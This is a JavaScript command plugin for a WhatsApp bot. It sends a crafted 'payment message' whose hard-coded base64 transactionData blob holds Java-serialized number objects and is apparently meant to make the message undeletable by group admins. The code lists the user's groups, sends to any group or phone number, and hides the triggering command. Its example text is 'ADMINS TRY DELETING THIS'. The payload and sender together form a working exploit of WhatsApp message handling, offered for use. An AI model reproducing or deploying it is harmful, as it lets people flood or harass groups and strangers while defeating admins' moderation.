'use strict';

const { cmd } = require('../cmd');
const { generateWAMessageFromContent, proto } = require('wahab-baileys');

// =========================================================================
// Edit your custom payment footer text here easily
const PAYMENT_FOOTER = "> 𝐏σєωяє∂ 𝐁y 𝐀ꪝ𝛂͜η̽ 𝐌ᴅ࿐🌷";
// =========================================================================

// ── Groups Fetch Helper ──
async function fetchUserGroups(sock) {
    let rawMap = {};
    try {
        if (typeof sock.groupFetchAllParticipating === 'function') {
            rawMap = await sock.groupFetchAllParticipating();
        }
    } catch { }
    
    if (!rawMap || !Object.keys(rawMap).length) {
        if (sock?.chats) {
            for (const [jid, chat] of Object.entries(sock.chats)) {
                if (jid.endsWith('@g.us')) {
                    rawMap[jid] = { id: jid, subject: chat.name || chat.subject || jid };
                }
            }
        }
    }

    const entries = Object.values(rawMap || {});
    entries.sort((a, b) => (a.subject || a.id || '').toLowerCase().localeCompare((b.subject || b.id || '').toLowerCase()));
    
    return entries.map((g, i) => ({ 
        index: i + 1, 
        jid: g.id, 
        name: g.subject || g.id.replace(/@g\.us$/, '') 
    }));
}

// ── Payment Message Sender Helper ──
async function sendPaymentMessage(conn, jid, textContent, quotedMsg) {
    const payloadObject = {
        "sendPaymentMessage": {
            "noteMessage": {
                "extendedTextMessage": {
                    "endCardTiles": [],
                    "text": `${textContent}\n\n${PAYMENT_FOOTER}`
                }
            },
            "transactionData": "BAAAAAAAAAAAAAAAAAAAAAMAAABYAFgAWAAAAAAAAAD/////////////////////FgAAADMARQBC\nADAARAA1ADkAMgA2ADAAMwAxADIAMQBBADEANwBBADgARQA4ADYAAAAAAP//////////////////\n//8XAAAAMQAyADAAMwA2ADMANAAwADQAMgAyADEANQA0ADEAMwA1ADYAQABnAC4AdQBzAAAAAAAA\nABi+NrmhAQAA/////wUAAABVAE4AUwBFAFQAAAABAAAAAAAAAP////8AAAAAAAAAAAAAAAD/////\nBQAAAFgALgAwAHcAMAAAAP////8DAAAAWABYAFgAAAADAAAAWABYAFgAAAAKAAAAAQAAAAAAAAAB\nAAAAIwAAAAEAAAAjAAAAFAAAAGoAYQB2AGEALgBtAGEAtABoAC4AQgBpAGcARABlAGMAaQBtAGEA\nbAAAAAAAIgEAAKztAAVzcgAUamF2YS5tYXRoLkJpZ0RlY2ltYWxUxxVX+YEoTwMAAkkABXNjYWxl\TAAGaW50VmFsdAAWTGphdmEvbWF0aC9CaWdJbnRlZ2VyO3hyABBqYXZhLmxhbmcuTnVtYmVyhqyV\nHQuU4IsCAAB4cAAAAAFzcgAUamF2YS5tYXRoLkJpZ0ludGVnZXKM/J8fqTv7HQMABkkACGJpdENv\ndW50SQAJYml0TGVuZ3RoSQATZmlyc3ROb256ZXJvQnl0ZU51bUkADGxvd2VzdFNldEJpdEkABnNp\nd251bVsACW1hZ25pdHVkZXQAAltCeHEAfgACAAAAAAAAAAAAAAAAAAAAAAAAAAB1cgACW0Ks8xf4\nBghU4AIAAHhwAAAAAHh4AAABAAAAFAAAAGoAYQB2AGEALgBtAGEAtABoAC4AQgBpAGcARABlAGMA\naQBtAGEAbAAAAAAAIgEAAKztAAVzcgAUamF2YS5tYXRoLkJpZ0ludGVnZXKM/J8fqTv7HQMABkkA\nCGJpdENvdW50SQAJYml0TGVuZ3RoSQATZmlyc3ROb256ZXJvQnl0ZU51bUkADGxvd2VzdFNldEJp\ndEkABnNpZ251bVsACW1hZ25pdHVkZXQAAltCeHEAfgACAAAAAAAAAAAAAAAAAAAAAAAAAAB1cgACW0Ks\n8xf4BghU4AIAAHhwAAAAAHh4AAABAAAA\n"
        }
    };

    const extractedPayload = proto.Message.fromObject(payloadObject);
    const generatedMessage = generateWAMessageFromContent(jid, extractedPayload, { userJid: conn.user.id });

    await conn.relayMessage(jid, generatedMessage.message, {
        messageId: generatedMessage.key.id,
        ...(quotedMsg ? { quoted: quotedMsg } : {})
    });
}

cmd({
    pattern:  'permanetmsg',
    alias:    ['pmsg', 'paymsg','undel'],
    desc:     'Send admin-proof payment style message in groups or via DM with target selection',
    category: 'tools',
    react:    '💳',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    try {
        const from = ctx.jid;
        const rawText = ctx.text ? ctx.text.trim() : '';

        if (!rawText) {
            return ctx.usage('permanetmsg <Your Text> OR permanetmsg <Your Text>, <Group Number / JID / Number>');
        }

        // 1. Agar command kisi Group mein chalayi gayi hai (@g.us)
        if (from.endsWith('@g.us')) {
            await sendPaymentMessage(conn, from, rawText, ctx.msg);
            try { 
                if (ctx.msg && ctx.msg.key) {
                    await conn.sendMessage(from, { delete: ctx.msg.key }); 
                }
            } catch (e) {}
            return;
        } 

        // 2. Agar command Bot ke Self DM (Inbox) mein chalayi gayi hai
        else {
            const groups = await fetchUserGroups(conn);

            // Agar user ne comma (,) ke sath target diya ho (e.g. .pmsg Hello, 1)
            if (rawText.includes(',')) {
                const lastCommaIndex = rawText.lastIndexOf(',');
                const textContent = rawText.slice(0, lastCommaIndex).trim();
                const targetPart = rawText.slice(lastCommaIndex + 1).trim();

                if (!textContent) {
                    return await ctx.reply('❌ Baraye meharbani text bhi likhein. Misal: `.pmsg Hello, 1`');
                }

                let targetJid = '';

                // Agar target koi number index hai (jaise 1, 2, 3...)
                if (/^\d+$/.test(targetPart) && targetPart.length < 5) {
                    const idx = parseInt(targetPart, 10) - 1;
                    if (groups[idx]) {
                        targetJid = groups[idx].jid;
                    } else {
                        return await ctx.reply('❌ Diye gaye number ka koi group mojood nahi hai. Sahi list dekhne ke liye sirf `.pmsg` likhein.');
                    }
                } 
                // Agar target direct phone number ya full JID hai
                else {
                    targetJid = targetPart.includes('@s.whatsapp.net') || targetPart.includes('@g.us') ? targetPart : `${targetPart.replace(/\D/g, '')}@s.whatsapp.net`;
                }

                await sendPaymentMessage(conn, targetJid, textContent, ctx.msg);
                return await ctx.reply(`✅ Parmanet message successfully target par send ho gaya!`);
            }

            // Agar user ne sirf text diya hai bina comma ke, toh DM me saare active groups ki list show kar dein
            if (groups.length === 0) {
                return await ctx.reply('❌ Koi active groups nahi mile!');
            }

            let responseText = `💳 *PARMANENT MESSAGE SENDER*\n\nApne kisi group ya number par bhejne ka tarika:\n`;
            responseText += `_.pmsg [Aapka Text], [Group Number / JID / Phone Number]_\n\n*Aapke Available Groups:* \n\n`;

            groups.forEach((g) => {
                responseText += `${g.index}. ${g.name}\n`;
            });

            responseText += `\n*Misal ke tor par:* \n\`.pmsg ADMINS TRY DELETING THIS 🌚, 1\``;

            return await ctx.reply(responseText);
        }

    } catch (err) {
        console.error('[PaymentMsg Error]:', err);
        await ctx.reply(`❌ Error: ${err.message}`);
    }
});
